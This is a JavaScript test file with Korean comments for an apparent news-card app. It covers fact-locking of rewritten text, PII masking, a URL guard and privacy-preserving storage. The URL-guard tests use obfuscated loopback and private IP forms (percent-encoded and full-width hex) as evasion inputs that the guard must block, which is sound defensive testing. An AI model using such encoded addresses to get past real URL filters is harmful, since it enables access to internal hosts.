  assert.equal(fl(['이용자가 -5% 변했습니다.']).reason, 'number');
  const neg = { ...FL_SENT, title: '이용 요금 -5% 변동', facts: [] };
  assert.equal(fl(['이용 요금이 5% 변했습니다.'], neg).reason, 'number');
  assert.equal(fl(['이용 요금이 -5% 변했습니다.'], neg).ok, true);
  assert.equal(fl(['이용자가 5%p 늘었습니다.']).reason, 'number');
});

test('R1-factlock: 방향 부정어(증가했습니다 → 증가하지 않았습니다)는 direction, 원문 그대로는 통과', () => {
  assert.equal(fl(['이용자가 5% 증가했습니다.']).ok, true);
  assert.equal(fl(['이용자가 5% 증가하지 않았습니다.']).reason, 'direction');
  assert.equal(fl(['이용자가 5% 감소했습니다.']).reason, 'direction');
  const ext = { ...FL_SENT, title: '신청 기간 연장', facts: [] };
  assert.equal(fl(['신청 기간이 연장되지 않았습니다.'], ext).reason, 'direction');
});

test("R1-factlock: '오늘' · '줄 수 있는'은 방향(줄다)으로 오탐하지 않는다", () => {
  const up = { ...FL_SENT, title: '이용자 수가 늘었다', facts: [] };
  assert.equal(fl(['오늘 이용자 수가 늘었습니다.'], up).ok, true);
  assert.equal(fl(['오늘 혜택을 줄 수 있는 소식입니다.'], up).reason, 'new_fact');
  assert.equal(fl(['오늘 혜택을 줄 수 있는 소식입니다.'], { ...up, facts: ['오늘 혜택을 줄 수 있다.'] }).ok, true);
  assert.equal(fl(['이용자 수가 줄었습니다.'], up).reason, 'direction');
});

test('R1-factlock: 한국어 고유명사(서울시 → 부산시) 변조는 proper_noun', () => {
  assert.equal(fl(['지원금은 서울시 예산입니다.']).ok, true);
  assert.equal(fl(['지원금은 부산시 예산입니다.']).reason, 'proper_noun');
  assert.equal(fl(['지원금은 서울시청 예산입니다.']).reason, 'proper_noun');
  assert.equal(fl(['한국은행이 지원합니다.']).reason, 'proper_noun');
});

test('R1-factlock: facts가 배열이 아니거나 문자열 아닌 원소면 invalid_facts, verifyRefined는 되돌린다', () => {
  for (const facts of [undefined, null, '문자열', 42, { 0: 'a', length: 1 }, [1], [null], ['정상', { x: 1 }]]) {
    assert.equal(factLockCard(FL_SENT, { sid: 'cd_1', why: FL_WHY, facts }).reason, 'invalid_facts', JSON.stringify(facts));
  }
  assert.equal(factLockCard(FL_SENT, { sid: 'cd_1', why: 42, facts: [] }).reason, 'invalid_facts');
  const v = verifyRefined({ cards: [FL_SENT] }, { cards: [{ sid: 'cd_1', why: FL_WHY, facts: 'x' }] });
  assert.deepEqual(v.cards.cd_1, { ok: false, reason: 'invalid_facts' });
});

test('R1-factlock: 이음말에 새 사실(사건 · 숫자 · 고유명사 · 닫힌 목록 밖 낱말)이 있으면 verifyRefined가 버린다', () => {
  const bridges = ['다음 소식입니다.', '다음 소식은 행사 취소입니다.', '이어서 3건을 봅니다.', '이어서 Apple 소식입니다.', '이어서 부산시 이야기입니다.', '이어서 놀라운 반전이 기다립니다.', '마지막으로 정리합니다.', 42, null];
  const v = verifyRefined({ cards: [FL_SENT] }, { cards: [{ sid: 'cd_1', why: FL_WHY, facts: [] }], bridges });
  assert.deepEqual(v.bridges, ['다음 소식입니다.', '마지막으로 정리합니다.']);
});

test("R1-factlock: '매수하는 것을 추천'은 고위험(high_risk)으로 막는다", () => {
  assert.equal(isHighRisk('이 종목은 지금 매수하는 것을 추천합니다.'), true);
  assert.equal(fl(['지금 매수하는 것을 추천합니다.']).reason, 'high_risk');
  assert.equal(fl([], FL_SENT, `${FL_SENT.goalName}에 맞춰 매수하는 것을 추천합니다.`).reason, 'high_risk');
});

test('R1-nonce: 제목 160자 · 사이트 40자 절단이 넌스 토큰 한가운데를 자르지 않고, 남은 토큰은 모두 되살림 표에 있다', () => {
  for (let pad = 140; pad <= 160; pad += 1) {
    const card = rfCard({ title: `${'가'.repeat(pad)}[연락처 1] 끝`, siteName: `${'나'.repeat(30)}[이메일 1]` });
    const { payload, restore } = buildRefinePayload({ cards: [card], goals: [RF_GOAL], rng: seq(pad) });
    const c = payload.cards[0];
    assert.ok(c.title.length <= 160 && c.siteName.length <= 40);
    for (const f of [c.title, c.siteName]) {
      assert.ok(!/⟪[^⟫]*$/.test(f), `pad ${pad}: ${f.slice(-24)}`);
      assert.ok(!/(?:^|[^⟪])PII_/.test(f.replace(/⟪PII_[0-9a-f]{8}:[a-z]+:\d+⟫/g, '')), `pad ${pad}`);
    }
    const tokens = JSON.stringify(c).match(/⟪PII_[0-9a-f]{8}:[a-z]+:\d+⟫/g) || [];
    for (const t of tokens) assert.ok(restore[c.sid].table[t], t);
  }
  // 토큰이 끝에 걸치면 토큰 앞에서 자른다
  assert.equal(slicePreservingNonces(`가나다⟪PII_0123abcd:phone:1⟫`, 6), '가나다');
});

// ── R1: url-guard ──
test('R1-url: /50%/user%40gmail.com 은 외톨이 %에도 메일을 찾아 막고 가린 주소에 메일이 남지 않는다', () => {
  const r = guardUrl('https://a.example.com/50%/user%40gmail.com');
  assert.equal(r.reasonCode, 'url_pii_or_token');
  assert.equal(r.url, `https://a.example.com/${MASK_PATH}`);
  assert.ok(!/gmail|user/.test(r.url));
});

test('R1-url: 퍼센트 부호화 · 전각 16진 IP는 nonstandard_ip', () => {
  for (const u of ['https://%30x7f000001/', 'https://０ｘ７ｆ０００００１/', 'https://%30%78%37%66.0.0.1/', 'https://０ｘＣ０.０ｘＡ８.1.1/', 'https://０ｘ７ｆ.1/']) {
    const r = guardUrl(u);
    assert.equal(r.ok, false, u);
    assert.equal(r.reasonCode, 'nonstandard_ip', u);
    assert.equal(r.verdict, 'block', u);
  }
});

test('R1-url: 하이픈 없는 휴대전화 · 유선 번호(경로 · 질의)는 url_pii_or_token, 번호는 가린 주소에 없다', () => {
  for (const [u, num] of [['https://a.example.com/u/01098765432', '01098765432'], ['https://a.example.com/c/0212345678', '0212345678'], ['https://a.example.com/x?tel=0317654321', '0317654321'], ['https://a.example.com/p/0519876543/info', '0519876543']]) {
    const r = guardUrl(u);
    assert.equal(r.reasonCode, 'url_pii_or_token', u);
    assert.ok(!r.url.includes(num), r.url);
  }
});

test('R1-url: /reset/<UUID>는 UUID 예외보다 먼저 한 번 쓰는 동작 주소로 막는다', () => {
  const r = guardUrl('https://a.example.com/reset/550e8400-e29b-41d4-a716-446655440000');
  assert.equal(r.ok, false);
  assert.equal(r.reasonCode, 'one_shot_action_url');
  assert.ok(!r.url.includes('550e8400'));
  assert.equal(guardUrl('https://a.example.com/docs/550e8400-e29b-41d4-a716-446655440000').ok, true, 'reset 없는 UUID 경로는 통과');
});

test('R1-url: 다중 사용자 호스팅 a.github.io와 b.github.io는 서로 다른 사이트(출처 열쇠도 따로)', () => {
  assert.notEqual(registrableDomain('a.github.io'), registrableDomain('b.github.io'));
  assert.equal(registrableDomain('x.a.github.io'), 'a.github.io');
  assert.notEqual(sourceKeyOf({ url: 'https://a.github.io/post' }), sourceKeyOf({ url: 'https://b.github.io/post' }));
  assert.equal(guardUrl('https://a.github.io/post').verdict, 'safe');
  assert.equal(guardUrl('https://b.github.io/post').verdict, 'safe');
});

test('R1-url: 같은 브랜드 다른 TLD(naver.xyz)는 막지 않고 caution, 공식 naver.com은 safe', () => {
  for (const u of ['https://naver.xyz/', 'https://www.naver.xyz/news/1']) {
    const r = guardUrl(u);
    assert.equal(r.ok, true, u);
    assert.equal(r.verdict, 'caution', u);
  }
  assert.equal(guardUrl('https://news.naver.com/').verdict, 'safe');
  assert.equal(mergeVerdict(guardUrl('https://naver.xyz/').verdict, 'safe'), 'caution');
});

// ── R1: synk-pii-rules ──
test("R1-pii: '공동대표 김가람과 이나래'는 두 사람 모두 가린다(anonymize · maskFilterText)", () => {
  const a = pkg.anonymize({ text: '공동대표 김가람과 이나래' });
  assert.equal(a.packet, '공동대표 [대표 1]과 [대표 2]');
  assert.deepEqual(a.detections.map((d) => [d.original, d.masked]), [['김가람', true], ['이나래', true]]);
  const m = pkg.maskFilterText('공동대표 김가람과 이나래');
  assert.ok(!m.text.includes('김가람') && !m.text.includes('이나래'), m.text);
  assert.deepEqual(m.kinds, ['person']);
});

// ── R1: storage ──
function stdLocal(init = {}) {
  const m = new Map(Object.entries(init));
  return {
    getItem: (k) => (m.has(k) ? m.get(k) : null), setItem: (k, v) => { m.set(k, String(v)); }, removeItem: (k) => { m.delete(k); },
    get length() { return m.size; }, key: (i) => [...m.keys()][i] ?? null,
  };
}
const allValues = (ls) => Array.from({ length: ls.length }, (_, i) => ls.getItem(ls.key(i))).join('\n');
const allKeys = (ls) => Array.from({ length: ls.length }, (_, i) => ls.key(i)).sort();
const fakeLocks = () => ({ request: async (_name, fn) => fn() });
const STODAY = dayKeyOf(NOW);
const goalRow = (goalId, text, extra) => ({ goalId, text, keywords: [], excludeTerms: [], sensitivity: 'daily_taste', thirdParty: false, goalVersion: `v_${goalId}`, updatedAt: 'x', ...extra });
const decRow = (id, goalId, extra) => ({ itemId: id, decision: 'main', reasonCode: 'kept', goalId, title: `제목 ${id} 소식`, sensitivity: 'daily_taste', thirdParty: false, ...extra });
/** 메인 3장 상한(normalizeStoredMains)에 걸리지 않게 민감 행은 버림함 결정으로 둔다 */
const sensRow = (id, goalId, extra) => decRow(id, goalId, { decision: 'over_cap', reasonCode: 'over_cap_score', pinnedByUser: false, ...extra });

test('R1-storage: 민감 목표 · 민감 항목은 persistLocal: true여도 localStorage에 0바이트(민감 자료가 없는 저장과 바이트 동일), 메모리에는 남는다', async () => {
  const plain = { goals: [goalRow('g1', '구독 전환'), goalRow('g2', '분기 영업 보고', { sensitivity: 'work_strength' })], decisions: { it_a: decRow('it_a', 'g1'), it_w: decRow('it_w', 'g2', { sensitivity: 'work_strength' }) } };
  const sens = {
    goals: [goalRow('g3', '건강검진 결과', { sensitivity: 'sensitive_derived' }), goalRow('g4', '진료기록 원문', { sensitivity: 'sensitive_raw' }), goalRow('g5', '개인상담 메모', { sensitivity: 'work_strength', sensitive: true })],
    decisions: { it_raw: sensRow('it_raw', 'g1', { sensitivity: 'sensitive_raw', title: '주민 원문 소식' }), it_der: sensRow('it_der', 'g1', { sensitivity: 'sensitive_derived', title: '검진 추정 소식' }), it_3p: sensRow('it_3p', 'g1', { thirdParty: true, title: '남의 메일 소식' }), it_g3: sensRow('it_g3', 'g3', { title: '병원 예약 소식' }) },
  };
  const run = async (withSensitive) => {
    const ls = stdLocal();
    const s = createStorage({ localStorage: ls, locks: fakeLocks(), now: () => NOW, rng: seq(42) });
    assert.ok((await s.enablePersist()).ok);
    assert.equal(s.meta.persistLocal, true);
    const goals = withSensitive ? [...plain.goals, ...sens.goals] : plain.goals;
    const decisions = withSensitive ? { ...plain.decisions, ...sens.decisions } : plain.decisions;
    assert.ok((await s.save((b) => ({ ...b, profile: { ...b.profile, goals }, days: { [STODAY]: { decisions } } }))).ok);
    return { ls, s };
  };
  const a = await run(true), b = await run(false);
  assert.deepEqual(allKeys(a.ls), allKeys(b.ls));
  assert.equal(allValues(a.ls), allValues(b.ls), '민감 자료가 기기에 쓴 바이트는 0');
  const disk = allValues(a.ls);
  for (const w of ['건강검진', '진료기록', '개인상담', 'g3', 'g4', 'g5', 'it_raw', 'it_der', 'it_3p', 'it_g3', '주민 원문', '검진 추정', '남의 메일', '병원 예약']) assert.ok(!disk.includes(w), w);
  assert.ok(disk.includes('분기 영업 보고'), 'work_strength 목표는 기기에 남는다');
  const mem = a.s.load();
  assert.equal(mem.profile.goals.length, 5, '메모리에는 민감 목표가 있다');
  assert.equal(Object.keys(mem.days[STODAY].decisions).length, 6);
  // 민감 자료만 저장해도 기기 번들은 빈 번들과 같은 바이트
  const ls = stdLocal(), ls0 = stdLocal();
  const s1 = createStorage({ localStorage: ls, locks: fakeLocks(), now: () => NOW, rng: seq(5) });
  const s0 = createStorage({ localStorage: ls0, locks: fakeLocks(), now: () => NOW, rng: seq(5) });
  await s1.enablePersist(); await s0.enablePersist();
  await s1.save((x) => ({ ...x, profile: { ...x.profile, goals: sens.goals }, days: { [STODAY]: { decisions: sens.decisions } } }));
  // 남는 것은 날짜 칸(빈 decisions) 하나뿐: 민감 자료 바이트는 0
  await s0.save((x) => ({ ...x, days: { [STODAY]: { decisions: {} } } }));
  assert.equal(allValues(ls), allValues(ls0));
  assert.deepEqual(JSON.parse(ls.getItem(bundleKey(s1.meta.subjectId))).profile.goals, []);
});

test('R1-storage: 손상 메타면 STORAGE_LOCKED로 save · enablePersist · login · logout 거부, wipeAll이 손상 메타를 지워 복구', async () => {
  const ls = stdLocal({ [STORE.META_KEY]: '{"subjectId":"a-1","persistLocal":"yes"', [bundleKey('a-1')]: '{"rev":1}', 'keep.other': '1' });
  const s = createStorage({ localStorage: ls, locks: fakeLocks(), now: () => NOW, rng: seq(8) });
  const o = s.open();
  assert.equal(o.code, 'STORAGE_LOCKED');
  assert.equal(s.locked, true);
  assert.deepEqual(await s.save((b) => b), { ok: false, code: 'STORAGE_LOCKED' });
  assert.deepEqual(await s.enablePersist(), { ok: false, code: 'STORAGE_LOCKED' });
  assert.deepEqual(await s.login('abcdef12', 'import'), { ok: false, code: 'STORAGE_LOCKED' });
  assert.deepEqual(await s.login('abcdef12', 'wipe'), { ok: false, code: 'STORAGE_LOCKED' });
  assert.deepEqual(await s.logout({ explicit: true }), { ok: false, code: 'STORAGE_LOCKED' });
  assert.deepEqual(await s.logout({ explicit: false }), { ok: false, code: 'STORAGE_LOCKED' });
  assert.equal(ls.getItem(STORE.META_KEY), '{"subjectId":"a-1","persistLocal":"yes"', '거절 중에는 손상 메타를 덮지 않는다');
  const e = s.meta.wipeEpoch;
  assert.ok((await s.wipeAll()).ok);
  assert.equal(s.locked, false);
  assert.equal(s.meta.wipeEpoch, e + 1);
  assert.deepEqual(allKeys(ls), ['keep.other'], '손상 메타 · 번들 삭제, 남의 열쇠는 유지');
  // 복구 뒤에는 다시 켜고 저장 · 다시 열기가 된다
  assert.ok((await s.enablePersist()).ok);
  assert.ok((await s.save((b) => ({ ...b, seen: [{ hash: 'a'.repeat(16), dayKey: STODAY }] }))).ok);
  const t = createStorage({ localStorage: ls, locks: fakeLocks(), now: () => NOW });
  assert.equal(t.open().code, null);
  assert.equal(t.load().seen.length, 1);
});

test('R1-storage: 7일 보관은 달력 기준(오늘 - 6일까지), 하루 경계를 넘으면 24시간이 안 지나도 8일째는 지운다', async () => {
  let clock = NOW;
  const ls = stdLocal();
  const s = createStorage({ localStorage: ls, locks: fakeLocks(), now: () => clock, rng: seq(11) });
  await s.enablePersist();
  const shift = (d, n) => new Date(Date.parse(`${d}T00:00:00Z`) + n * 86400000).toISOString().slice(0, 10);
  const days = Object.fromEntries([0, -1, -3, -6, -7, -8, -30].map((n) => [shift(STODAY, n), { decisions: {} }]));
  assert.ok((await s.save((b) => ({ ...b, days }))).ok);
  assert.deepEqual(Object.keys(s.load().days).sort(), [-6, -3, -1, 0].map((n) => shift(STODAY, n)).sort());
  // 다음 달력 날로 넘어가는 가장 이른 시각(1시간 단위로 찾는다)
  let next = NOW;
  while (dayKeyOf(next) === STODAY) next += 3600000;
  assert.ok(next - NOW < 86400000, '24시간 안');
  clock = next;
  const t = createStorage({ localStorage: ls, locks: fakeLocks(), now: () => clock });
  t.open();
  const kept = Object.keys(t.load().days).sort();
  assert.ok(!kept.includes(shift(STODAY, -6)), '오늘 - 7일이 된 날은 버린다');
  assert.deepEqual(kept, [-3, -1, 0].map((n) => shift(STODAY, n)).sort());
});

test('R1-storage: REPORT_CODES는 session_summary를 포함해 서버 METRIC_CODES와 순서까지 일치', () => {
  assert.ok(REPORT_CODES.includes('session_summary'));
  assert.deepEqual([...REPORT_CODES], [...METRIC_CODES]);
  assert.ok(Object.isFrozen(REPORT_CODES));
  const r = createReporter({ enabled: () => true, rng: seq(1) });
  for (const c of REPORT_CODES) assert.equal(r.report(c, c === 'session_summary' ? { totalItems: 3 } : { count: 1 }).queued, true, c);
  assert.equal(r.report('page_view', { count: 1 }).code, 'VALUE');
});

test('R1-storage: flush 실패(던짐 · { ok: false })면 큐를 같은 순서 · 같은 eventId로 보존하고 다음 성공 때 보낸다', async () => {
  let mode = 'throw';
  const batches = [];
  const r = createReporter({ enabled: () => true, rng: seq(2), send: async (batch) => { batches.push(batch.map((e) => e.eventId)); if (mode === 'throw') throw new Error('offline'); if (mode === 'no') return { ok: false }; return { ok: true }; } });
  for (let i = 0; i < 3; i += 1) r.report('card_useful', { count: i });
  r.report('session_summary', { totalItems: 9, keptCards: 3 });
  const f1 = await r.flush();
  assert.equal(f1.ok, false);
  assert.equal(r.size, 4);
  mode = 'no';
  assert.equal((await r.flush()).ok, false);
  assert.equal(r.size, 4);
  mode = 'ok';
  assert.deepEqual(await r.flush(), { ok: true, sent: 4 });
  assert.equal(r.size, 0);
  assert.equal(batches.length, 3);
  assert.deepEqual(batches[0], batches[1]);
  assert.deepEqual(batches[0], batches[2], '같은 사건을 같은 순서로 다시 보낸다(중복 · 유실 0)');
});
